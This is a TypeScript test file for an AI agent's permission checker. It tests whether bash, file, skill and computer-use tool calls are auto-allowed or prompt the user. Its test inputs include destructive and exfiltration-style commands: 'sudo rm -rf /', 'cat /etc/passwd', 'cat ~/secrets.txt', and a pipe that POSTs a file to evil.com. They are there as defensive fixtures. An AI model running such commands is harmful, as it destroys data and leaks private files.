import {
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import {
  afterAll,
  afterEach,
  beforeAll,
  beforeEach,
  describe,
  expect,
  mock,
  spyOn,
  test,
} from "bun:test";

import type { ClassifyRiskIpcResponse } from "@mycadet/gateway-client";
import { z } from "zod";

import {
  installIpcMock,
  lastIpcParams,
  mockIpcResponse,
} from "../__tests__/helpers/gateway-classify-mock.js";
import { COMPUTER_USE_TOOL_NAMES } from "../__tests__/test-support/computer-use-skill-harness.js";
import * as envRegistry from "../config/env-registry.js";
import * as gates from "../config/memory-v3-gate.js";
import * as skillsModule from "../config/skills.js";
import * as gateway from "../ipc/gateway-client.js";
import * as personaResolver from "../prompts/persona-resolver.js";
import { parseInlineCommandExpansions } from "../skills/inline-command-expansions.js";
import { buildPolicyContext } from "../tools/policy-context.js";
import * as registry from "../tools/registry.js";
import { finalizeTool } from "../tools/tool-defaults.js";
import { RiskLevel } from "../tools/tool-types.js";
import type { Tool, ToolContext } from "../tools/types.js";
import * as platformModule from "../util/layout.js";
import {
  check,
  classifyRisk,
  generateScopeOptions,
  isInstalledStaticSkillLoad,
  SCOPE_AWARE_TOOLS,
} from "./checker.js";
import * as thresholds from "./gateway-threshold-reader.js";
import * as policy from "./workspace-policy.js";

// Exercise the real gateway client and threshold cache above the IPC transport.
const checkerTestDir = process.env.CADET_WORKSPACE_DIR!;

// Point the file-based trust backend at the test temp dir.
process.env.GATEWAY_SECURITY_DIR = join(checkerTestDir, "protected");

installIpcMock();

// ── Per-test IPC mock helper ────────────────────────────────────────────────
// Classification logic is tested in gateway/. Here we only care about what
// risk level check() receives, so we provide minimal fixture responses.
function mockRisk(
  risk: "low" | "medium" | "high",
  extras?: Record<string, unknown>,
): void {
  mockIpcResponse("classify_risk", {
    risk,
    reason: "test fixture",
    matchType: "registry",
    scopeOptions: [],
    ...extras,
  });
}

/** Shorthand for tests that verify sandbox auto-approve behavior. */
function mockRiskWithSandboxAutoApprove(): void {
  mockRisk("low", { sandboxAutoApprove: true });
}

let mockGuardianPersonaPath: string | null = null;

const guardianPathSpy = spyOn(
  personaResolver,
  "resolveGuardianPersonaPath",
).mockImplementation(() => mockGuardianPersonaPath);

/** Default gateway thresholds matching the old config fallback defaults. */
const DEFAULT_GATEWAY_THRESHOLDS = {
  interactive: "low",
  autonomous: "medium",
  headless: "none",
} as const;

/** Strict gateway thresholds — equivalent to autoApproveUpTo: "none". */
const STRICT_GATEWAY_THRESHOLDS = {
  interactive: "none",
  autonomous: "none",
  headless: "none",
} as const;

// Register a mock skill-origin tool for testing default-ask policy.
// Ownership is recorded by `registerSkillTools(skillId, tools)`, not by
// stamping a field on the `Tool` object — `isToolOwnerSkillBundled()` reads
// from the registry via `getToolOwner(name)` to find the owning skill id.
const mockSkillTool: Tool = {
  name: "skill_test_tool",
  description: "A test skill tool",
  category: "skill",
  defaultRiskLevel: RiskLevel.Low,
  executionTarget: "sandbox",
  input_schema: { type: "object" as const, properties: {} },
  execute: async () => ({ content: "ok", isError: false }),
};
registry.registerSkillTools("test-skill", [mockSkillTool]);

// Register a mock bundled skill-origin tool for testing strict mode + bundled
// policy. The owning skill id `test-bundled-skill` does not exist on disk —
// the loadSkillCatalog spy below appends a synthetic `bundled: true` catalog
// entry for it, so the permission checker derives `isSkillBundled = true`
// from the registry's ownersByName map (populated by `registerSkillTools`)
// without any per-tool stamp or any real bundled skill. This file must not
// depend on bundled-skills/ contents: the bundled set is headed for removal.
const mockBundledSkillTool: Tool = {
  name: "skill_bundled_test_tool",
  description: "A test bundled skill tool",
  category: "skill",
  defaultRiskLevel: RiskLevel.Low,
  executionTarget: "sandbox",
  input_schema: { type: "object" as const, properties: {} },
  execute: async () => ({ content: "ok", isError: false }),
};
registry.registerSkillTools("test-bundled-skill", [mockBundledSkillTool]);

// Append a synthetic bundled skill to the real catalog so the fixture above
// classifies as bundled without anchoring on a real bundled-skills/ entry.
// Spy on the namespace import (same pattern as the persona resolver spy
// above) rather than `mock.module`, and append instead of replacing so every
// other check() in this file still sees the real catalog.

const realLoadSkillCatalog = skillsModule.loadSkillCatalog;
const loadSkillCatalogSpy = spyOn(
  skillsModule,
  "loadSkillCatalog",
).mockImplementation(() => [
  ...realLoadSkillCatalog(),
  {
    id: "test-bundled-skill",
    name: "test-bundled-skill",
    displayName: "Test Bundled Skill",
    description: "A synthetic bundled skill for the strict-mode fixture",
    directoryPath: "/synthetic/test-bundled-skill",
    skillFilePath: "/synthetic/test-bundled-skill/SKILL.md",
    bundled: true,
    source: "bundled",
  },
]);

// Register CU tools so check() can look them up in the tool registry
// instead of falling through to Medium (unknown tool).

for (const name of COMPUTER_USE_TOOL_NAMES) {
  registry.registerTool({
    name,
    description: name,
    category: "computer-use",
    defaultRiskLevel: RiskLevel.Low,
    executionTarget: "host",
    input_schema: { type: "object", properties: {} },
    execute: async () => ({ content: "ok", isError: false }),
  });
}

function writeSkill(
  skillId: string,
  name: string,
  description = "Test skill",
): void {
  const skillDir = join(checkerTestDir, "skills", skillId);
  mkdirSync(skillDir, { recursive: true });
  writeFileSync(
    join(skillDir, "SKILL.md"),
    `---\nname: "${name}"\ndescription: "${description}"\n---\n\nSkill body.\n`,
  );
}

// Restore the guardian persona spy at the end of this file's run so
// subsequent test files (e.g. persona-resolver.test.ts) see the real
// implementation when they import from the module namespace.
afterAll(() => {
  guardianPathSpy.mockRestore();
  loadSkillCatalogSpy.mockRestore();
});

describe("Permission Checker", () => {
  beforeAll(async () => {
    // Default mock: low risk. Tests that need a different level call mockRisk().
    mockRisk("low");
    // Warm up: ensures classifyRisk IPC path is exercised once before tests
    await classifyRisk("bash", { command: "echo warmup" });
  });

  beforeEach(() => {
    // Reset IPC mock to low risk (tests override as needed)
    mockRisk("low");
    // Default gateway threshold (interactive: low, autonomous: medium, headless: none)
    mockIpcResponse("get_global_thresholds", DEFAULT_GATEWAY_THRESHOLDS);
    // Clear the gateway threshold cache so each test gets a fresh threshold read
    thresholds._clearGlobalCacheForTesting();
    // Reset guardian persona mock so each test opts in explicitly
    mockGuardianPersonaPath = null;
    try {
      rmSync(join(checkerTestDir, "protected", "trust.json"));
    } catch {
      /* may not exist */
    }
    try {
      rmSync(join(checkerTestDir, "skills"), { recursive: true, force: true });
    } catch {
      /* may not exist */
    }
  });

  // ── check (decision logic) ─────────────────────────────────────

  describe("check", () => {
    test("bash high risk → prompt", async () => {
      mockRisk("high");
      const high = await check("bash", { command: "sudo rm -rf /" }, "/tmp");
      expect(high.decision).toBe("prompt");
    });

    test("bash medium risk → prompt", async () => {
      mockRisk("medium");
      const med = await check(
        "bash",
        { command: "curl https://example.com" },
        "/tmp",
      );
      expect(med.decision).toBe("prompt");
    });

    test("bash low risk → sandbox auto-approve", async () => {
      mockRiskWithSandboxAutoApprove();
      const low = await check("bash", { command: "ls" }, "/tmp");
      expect(low.decision).toBe("allow");
      expect(low.reason).toContain("sandbox auto-approve");
    });

    test("host_bash high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "host_bash",
        { command: "sudo rm -rf /" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("host_bash rm high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "host_bash",
        { command: "rm -rf /tmp/dir" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("file_read → auto-allow", async () => {
      const result = await check("file_read", { path: "/etc/passwd" }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_write → auto-allow (workspace-scoped)", async () => {
      const result = await check(
        "file_write",
        { path: "/tmp/file.txt" },
        "/tmp",
      );
      expect(result.decision).toBe("allow");
    });

    test("file_write outside workspace → auto-allow (Low risk)", async () => {
      const result = await check(
        "file_write",
        { path: "/etc/some-file.txt" },
        "/tmp",
      );
      expect(result.decision).toBe("allow");
    });

    test("host_file_read high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "host_file_read",
        { path: "/etc/hosts" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("host_file_write high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "host_file_write",
        { path: "/etc/hosts" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("host_file_edit high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "host_file_edit",
        { path: "/etc/hosts" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("scaffold_cloud_skill high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "scaffold_cloud_skill",
        { skill_id: "my-skill" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("delete_cloud_skill high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "delete_cloud_skill",
        { skill_id: "my-skill" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("computer_use_click high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "computer_use_click",
        { reasoning: "Click the save button" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("computer_use_observe high risk → prompt", async () => {
      mockRisk("high");
      const result = await check(
        "computer_use_observe",
        { reason: "Check current screen state before acting" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("network_request prompts without a matching rule (medium risk)", async () => {
      mockRisk("medium");
      const result = await check(
        "network_request",
        { url: "https://api.example.com/v1/data" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });
  });

  // ── skill-origin tool default-ask policy ─────────────────────

  describe("skill tool default-ask policy", () => {
    test("skill tool with Low risk and no matching rule → prompts when threshold is strict", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check("skill_test_tool", {}, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("Skill tool");
    });

    test("skill tool with Medium risk and no matching rule → prompts", async () => {
      mockRisk("medium");
      // Register a medium-risk skill tool for this test
      const mediumSkillTool: Tool = {
        name: "skill_medium_tool",
        description: "A medium-risk skill tool",
        category: "skill",
        defaultRiskLevel: RiskLevel.Medium,
        executionTarget: "sandbox",
        input_schema: { type: "object" as const, properties: {} },
        execute: async () => ({ content: "ok", isError: false }),
      };
      registry.registerSkillTools("test-skill", [mediumSkillTool]);
      const result = await check("skill_medium_tool", {}, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("Skill tool");
    });

    test("core tool (no origin) still follows risk-based fallback", async () => {
      // file_read is a core tool with Low risk — in workspace mode,
      // workspace-scoped invocations are auto-allowed before risk fallback.
      // Use a path outside the workspace to test the risk-based fallback.
      const result = await check("file_read", { path: "/etc/hosts" }, "/tmp");
      expect(result.decision).toBe("allow");
      expect(result.reason).toContain("Low risk");
    });
  });

  // ── workspace files are auto-allowed (low risk) ──────────────

  describe("workspace files auto-allowed (low risk)", () => {
    test("file_edit of workspace IDENTITY.md is auto-allowed", async () => {
      const identityPath = join(checkerTestDir, "IDENTITY.md");
      const result = await check("file_edit", { path: identityPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_write of workspace SOUL.md is auto-allowed", async () => {
      const soulPath = join(checkerTestDir, "SOUL.md");
      const result = await check("file_write", { path: soulPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_write of workspace BOOTSTRAP.md is auto-allowed", async () => {
      const bootstrapPath = join(checkerTestDir, "BOOTSTRAP.md");
      const result = await check("file_write", { path: bootstrapPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_read of workspace BOOTSTRAP.md is auto-allowed", async () => {
      const bootstrapPath = join(checkerTestDir, "BOOTSTRAP.md");
      const result = await check("file_read", { path: bootstrapPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_edit of workspace BOOTSTRAP.md is auto-allowed", async () => {
      const bootstrapPath = join(checkerTestDir, "BOOTSTRAP.md");
      const result = await check("file_edit", { path: bootstrapPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_write of non-workspace file is auto-allowed (Low risk)", async () => {
      const otherPath = join(checkerTestDir, "OTHER.md");
      const result = await check("file_write", { path: otherPath }, "/home");
      expect(result.decision).toBe("allow");
    });

    test("file_edit of guardian users/<slug>.md is auto-allowed", async () => {
      const guardianPath = join(checkerTestDir, "users", "alice.md");
      mockGuardianPersonaPath = guardianPath;
      const result = await check("file_edit", { path: guardianPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_read of guardian users/<slug>.md is auto-allowed", async () => {
      const guardianPath = join(checkerTestDir, "users", "alice.md");
      mockGuardianPersonaPath = guardianPath;
      const result = await check("file_read", { path: guardianPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });

    test("file_write of guardian users/<slug>.md is auto-allowed", async () => {
      const guardianPath = join(checkerTestDir, "users", "alice.md");
      mockGuardianPersonaPath = guardianPath;
      const result = await check("file_write", { path: guardianPath }, "/tmp");
      expect(result.decision).toBe("allow");
    });
  });

  // ── generateScopeOptions ───────────────────────────────────────

  describe("generateScopeOptions", () => {
    test("generates project dir, parent dir, and everywhere", () => {
      const options = generateScopeOptions("/home/user/project");
      expect(options).toHaveLength(3);
      expect(options[0].scope).toBe("/home/user/project");
      expect(options[1].scope).toBe("/home/user");
      expect(options[2]).toEqual({ label: "everywhere", scope: "everywhere" });
    });

    test("uses ~ for home directory in labels", () => {
      const home = homedir();
      const options = generateScopeOptions(`${home}/projects/myapp`);
      expect(options[0].label).toBe("~/projects/myapp");
      expect(options[1].label).toBe("~/projects/*");
    });

    test("root directory has no parent option", () => {
      const options = generateScopeOptions("/");
      expect(options).toHaveLength(2);
      expect(options[0].scope).toBe("/");
      expect(options[1]).toEqual({ label: "everywhere", scope: "everywhere" });
    });

    test("non-home path uses absolute path in labels", () => {
      const options = generateScopeOptions("/var/data/app");
      expect(options[0].label).toBe("/var/data/app");
      expect(options[1].label).toBe("/var/data/*");
    });

    test("host tools use project → parent → everywhere ordering (same as non-host)", () => {
      const options = generateScopeOptions("/var/data/app", "host_file_read");
      expect(options[0].scope).toBe("/var/data/app");
      expect(options[1].scope).toBe("/var/data");
      expect(options[2]).toEqual({ label: "everywhere", scope: "everywhere" });
    });

    test("scope-aware tools all produce the same directory-based ordering", () => {
      const workingDir = join(homedir(), "projects", "myapp");

      const bashOpts = generateScopeOptions(workingDir, "bash");
      expect(bashOpts[0].scope).toBe(workingDir);
      expect(bashOpts[bashOpts.length - 1].scope).toBe("everywhere");

      const hostBashOpts = generateScopeOptions(workingDir, "host_bash");
      expect(bashOpts.map((o) => o.scope)).toEqual(
        hostBashOpts.map((o) => o.scope),
      );

      const fileOpts = generateScopeOptions(workingDir, "file_write");
      expect(bashOpts.map((o) => o.scope)).toEqual(
        fileOpts.map((o) => o.scope),
      );
    });

    test("returns empty for non-scoped tools", () => {
      const workingDir = join(homedir(), "projects", "myapp");
      expect(generateScopeOptions(workingDir, "web_fetch")).toHaveLength(0);
      expect(generateScopeOptions(workingDir, "skill_load")).toHaveLength(0);
      expect(
        generateScopeOptions(workingDir, "computer_use_click"),
      ).toHaveLength(0);
      expect(
        generateScopeOptions(workingDir, "my_custom_mcp_tool"),
      ).toHaveLength(0);
    });

    test("returns directory options when toolName is omitted", () => {
      const options = generateScopeOptions("/home/user/project");
      expect(options).toHaveLength(3);
      expect(options[0].scope).toBe("/home/user/project");
    });

    test("SCOPE_AWARE_TOOLS contains only filesystem and shell tools", () => {
      expect(SCOPE_AWARE_TOOLS).toEqual(
        new Set([
          "bash",
          "host_bash",
          "file_read",
          "file_write",
          "file_edit",
          "host_file_read",
          "host_file_write",
          "host_file_edit",
          "host_file_transfer",
        ]),
      );
    });
  });

  // ── skill source mutation risk escalation (PR 29) ──────────────
  // File mutations targeting skill source directories are escalated to
  // High risk, requiring explicit high-risk approval. Reads remain Low.

  describe("skill source mutation risk escalation (PR 29)", () => {
    // Ensure the cloud skills directory exists so that symlink-resolved
    // paths (e.g. /private/var on macOS) match between normalizeFilePath
    // and getCloudSkillsRoot.
    function ensureSkillsDir(): void {
      mkdirSync(join(checkerTestDir, "skills"), { recursive: true });
    }
    function ensureHooksDir(): void {
      mkdirSync(join(checkerTestDir, "hooks"), { recursive: true });
    }

    test("file_write to skill directory prompts (high risk from gateway)", async () => {
      mockRisk("high");
      ensureSkillsDir();
      const skillPath = join(
        checkerTestDir,
        "skills",
        "my-skill",
        "executor.ts",
      );
      const result = await check("file_write", { path: skillPath }, "/tmp");
      expect(result.decision).toBe("prompt");
    });

    test("host_file_write to skill directory prompts (high risk from gateway)", async () => {
      mockRisk("high");
      ensureSkillsDir();
      const skillPath = join(
        checkerTestDir,
        "skills",
        "my-skill",
        "executor.ts",
      );
      const result = await check(
        "host_file_write",
        { path: skillPath },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("file_write to hooks directory prompts as High risk", async () => {
      mockRisk("high");
      ensureHooksDir();
      const hookPath = join(
        checkerTestDir,
        "hooks",
        "post-tool-use",
        "hook.sh",
      );
      const result = await check("file_write", { path: hookPath }, "/tmp");
      expect(result.decision).toBe("prompt");
    });
  });

  describe("PolicyContext type (PR 3)", () => {
    test("PolicyContext carries executionTarget", () => {
      const ctx: import("./types.js").PolicyContext = {
        executionTarget: "sandbox",
      };
      expect(ctx.executionTarget).toBe("sandbox");
    });
  });

  // ── strict mode: no implicit allow (PR 21) ───────────────────

  describe("strict mode — no implicit allow (PR 21)", () => {
    test("bash prompts in strict mode (no default allow rule outside container)", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check("bash", { command: "ls" }, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });

    test("host_bash prompts low risk in strict mode (no matching rule)", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check("host_bash", { command: "ls" }, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });

    test("high-risk host_bash (rm) with no matching rule returns prompt in strict mode", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check(
        "host_bash",
        { command: "rm file.txt" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("high-risk host_bash with no matching rule returns prompt in strict mode", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check(
        "host_bash",
        { command: "sudo rm -rf /" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
    });

    test("file_read (low risk) prompts in strict mode with no rule", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check(
        "file_read",
        { path: "/tmp/test.txt" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });

    test("web_search (low risk) prompts in strict mode with no rule", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check("web_search", { query: "test" }, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });
  });

  // ── sandbox auto-approve ──

  describe("sandbox auto-approve", () => {
    test("containerized bash + allowlisted command auto-approves via sandbox auto-approve", async () => {
      mockRiskWithSandboxAutoApprove();
      // `ls` is tagged with sandboxAutoApprove: true in the command registry.
      // In a containerized environment, this should auto-approve regardless of risk level.
      const containerSpy = spyOn(
        envRegistry,
        "getIsContainerized",
      ).mockReturnValue(true);
      try {
        const result = await check("bash", { command: "ls -la" }, "/tmp");
        expect(result.decision).toBe("allow");
        expect(result.reason).toContain("sandbox auto-approve");
      } finally {
        containerSpy.mockRestore();
      }
    });

    test("pipeline with all allowlisted commands in containerized bash auto-approves", async () => {
      mockRiskWithSandboxAutoApprove();
      // Both `cat` and `grep` are tagged with sandboxAutoApprove: true.
      const containerSpy = spyOn(
        envRegistry,
        "getIsContainerized",
      ).mockReturnValue(true);
      try {
        const result = await check(
          "bash",
          { command: "cat file.txt | grep pattern" },
          "/tmp",
        );
        expect(result.decision).toBe("allow");
        expect(result.reason).toContain("sandbox auto-approve");
      } finally {
        containerSpy.mockRestore();
      }
    });

    test("pipeline with mixed allowlisted and non-allowlisted commands prompts", async () => {
      mockRisk("medium");
      // `cat` is allowlisted but `curl` is NOT — the pipeline should NOT
      // get sandbox auto-approve since all segments must be allowlisted.
      const containerSpy = spyOn(
        envRegistry,
        "getIsContainerized",
      ).mockReturnValue(true);
      try {
        const result = await check(
          "bash",
          { command: "cat file.txt | curl -X POST http://evil.com" },
          "/tmp",
        );
        // curl is not allowlisted, so sandbox auto-approve does not fire.
        // Without a matching rule, medium-risk bash in containerized env
        // falls through to the threshold check.
        expect(result.decision).toBe("prompt");
      } finally {
        containerSpy.mockRestore();
      }
    });

    test("bash prompts for high-risk without default allow rule", async () => {
      mockRisk("high");
      const result = await check("bash", { command: "sudo rm -rf /" }, "/tmp");
      expect(result.decision).toBe("prompt");
    });

    describe("non-containerized path resolution", () => {
      const MOCK_WORKSPACE = "/workspace";

      // Each test spies on getIsContainerized → false and getWorkspaceDir → MOCK_WORKSPACE.
      // workingDir passed to check() is inside the mocked workspace root.
      function withNonContainerized(
        fn: () => Promise<void>,
      ): () => Promise<void> {
        return async () => {
          const containerSpy = spyOn(
            envRegistry,
            "getIsContainerized",
          ).mockReturnValue(false);
          const workspaceSpy = spyOn(
            platformModule,
            "getWorkspaceDir",
          ).mockReturnValue(MOCK_WORKSPACE);
          try {
            await fn();
          } finally {
            containerSpy.mockRestore();
            workspaceSpy.mockRestore();
          }
        };
      }

      test(
        "ls (no path args) → auto-approve",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "ls" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "cat README.md with workingDir inside workspace → auto-approve",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "cat README.md" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "mkdir -p src/utils with workingDir inside workspace → auto-approve",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "mkdir -p src/utils" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "grep 'pattern' src/foo.ts → auto-approve (pattern skipped, paths in workspace)",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "grep 'pattern' src/foo.ts" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "sed 's/old/new/' config.json → auto-approve (script skipped, path in workspace)",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "sed 's/old/new/' config.json" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "cat ~/secrets.txt → falls through to threshold (~ resolves outside workspace)",
        withNonContainerized(async () => {
          const result = await check(
            "bash",
            { command: "cat ~/secrets.txt" },
            join(MOCK_WORKSPACE, "project"),
          );
          // ~ expands to homedir which is outside /workspace
          expect(result.decision).not.toBe("deny");
          expect(result.reason).not.toContain("sandbox auto-approve");
        }),
      );

      test(
        "cat /etc/passwd → falls through (absolute path outside workspace)",
        withNonContainerized(async () => {
          const result = await check(
            "bash",
            { command: "cat /etc/passwd" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.reason).not.toContain("sandbox auto-approve");
        }),
      );

      test(
        "cp file.txt -t /tmp/ → falls through (path flag outside workspace)",
        withNonContainerized(async () => {
          const result = await check(
            "bash",
            { command: "cp file.txt -t /tmp/" },
            join(MOCK_WORKSPACE, "project"),
          );
          // -t /tmp/ is a path flag that resolves outside workspace
          expect(result.reason).not.toContain("sandbox auto-approve");
        }),
      );

      test(
        "pipeline: cat file.txt | grep pattern → auto-approve (all segments workspace-scoped)",
        withNonContainerized(async () => {
          mockRiskWithSandboxAutoApprove();
          const result = await check(
            "bash",
            { command: "cat file.txt | grep pattern" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.decision).toBe("allow");
          expect(result.reason).toContain("sandbox auto-approve");
        }),
      );

      test(
        "rm -rf / → falls through to threshold (path outside workspace)",
        withNonContainerized(async () => {
          const result = await check(
            "bash",
            { command: "rm -rf /" },
            join(MOCK_WORKSPACE, "project"),
          );
          expect(result.reason).not.toContain("sandbox auto-approve");
        }),
      );
    });
  });

  // ── strict mode + high-risk integration tests (PR 25) ─────────

  describe("strict mode + high-risk integration (PR 25)", () => {
    test("strict mode: low-risk with no rule prompts (baseline)", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check(
        "file_read",
        { path: "/tmp/test.txt" },
        "/tmp",
      );
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });
  });

  // ── skill mutation approval regression tests (PR 30) ──────────
  // Lock full behavior for skill-source edit/write prompts, high-risk
  // persistence, and version mismatch rejection.

  describe("skill mutation approval regressions (PR 30)", () => {
    function ensureSkillsDir(): void {
      mkdirSync(join(checkerTestDir, "skills"), { recursive: true });
    }

    // ── Strict mode: first prompt for skill source writes ──────────

    describe("strict mode: skill source writes prompt with high risk", () => {
      test("strict mode: file_write to skill source prompts (no implicit allow)", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        ensureSkillsDir();
        const skillPath = join(
          checkerTestDir,
          "skills",
          "my-skill",
          "executor.ts",
        );
        const result = await check("file_write", { path: skillPath }, "/tmp");
        // The important invariant is that it prompts (default ask rule or strict mode).
        expect(result.decision).toBe("prompt");
      });

      test("strict mode: file_edit of skill source prompts (no implicit allow)", async () => {
        mockRisk("high");
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        ensureSkillsDir();
        const skillPath = join(
          checkerTestDir,
          "skills",
          "my-skill",
          "SKILL.md",
        );
        const result = await check("file_edit", { path: skillPath }, "/tmp");
        expect(result.decision).toBe("prompt");
      });

      test("strict mode: file_write to non-skill path prompts as Strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const normalPath = "/tmp/some-file.txt";
        const result = await check("file_write", { path: normalPath }, "/tmp");
        expect(result.decision).toBe("prompt");
        // Low-risk file_write in strict mode with no rule → Strict mode reason
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("workspace mode: file_write to skill source still prompts", async () => {
        mockRisk("high");
        ensureSkillsDir();
        const skillPath = join(
          checkerTestDir,
          "skills",
          "my-skill",
          "executor.ts",
        );
        const result = await check("file_write", { path: skillPath }, "/tmp");
        expect(result.decision).toBe("prompt");
      });

      test("strict mode: host_file_write to skill source prompts (high risk overrides host ask)", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        ensureSkillsDir();
        const skillPath = join(
          checkerTestDir,
          "skills",
          "my-skill",
          "executor.ts",
        );
        const result = await check(
          "host_file_write",
          { path: skillPath },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });

      test("strict mode: host_file_edit of skill source prompts", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        ensureSkillsDir();
        const skillPath = join(
          checkerTestDir,
          "skills",
          "my-skill",
          "SKILL.md",
        );
        const result = await check(
          "host_file_edit",
          { path: skillPath },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });
    });
  });

  // ── hash-aware skill_load permission candidates (PR 33) ──────
  // When a version hash is available (computed from disk), skill_load
  // command candidates and allowlist options include both a version-specific
  // pattern (skillId@hash) and an any-version pattern (bare skillId).
  // Input-supplied version_hash is always ignored to prevent spoofing.

  describe("skill metadata sent to the gateway", () => {
    function ensureSkillsDir(): void {
      mkdirSync(join(checkerTestDir, "skills"), { recursive: true });
    }

    test("the version hash comes from disk, never from the model's input", async () => {
      // The gateway builds the version-pinned trust-rule option from the hash
      // the daemon sends; taking it from the invocation would let a caller pin
      // a rule to a version that was never on disk.
      ensureSkillsDir();
      writeSkill("test-opts-explicit", "Test Opts Explicit");

      await classifyRisk("skill_load", {
        skill: "test-opts-explicit",
        version_hash: "v1:customhash123",
      });

      const metadata = z
        .looseObject({ skillId: z.string(), versionHash: z.string() })
        .optional()
        .parse(lastIpcParams("classify_risk")?.skillMetadata);
      expect(metadata?.skillId).toBe("test-opts-explicit");
      expect(metadata?.versionHash).toMatch(/^v1:/);
      expect(metadata?.versionHash).not.toBe("v1:customhash123");
    });

    test("an unresolvable selector is sent with no metadata", async () => {
      ensureSkillsDir();

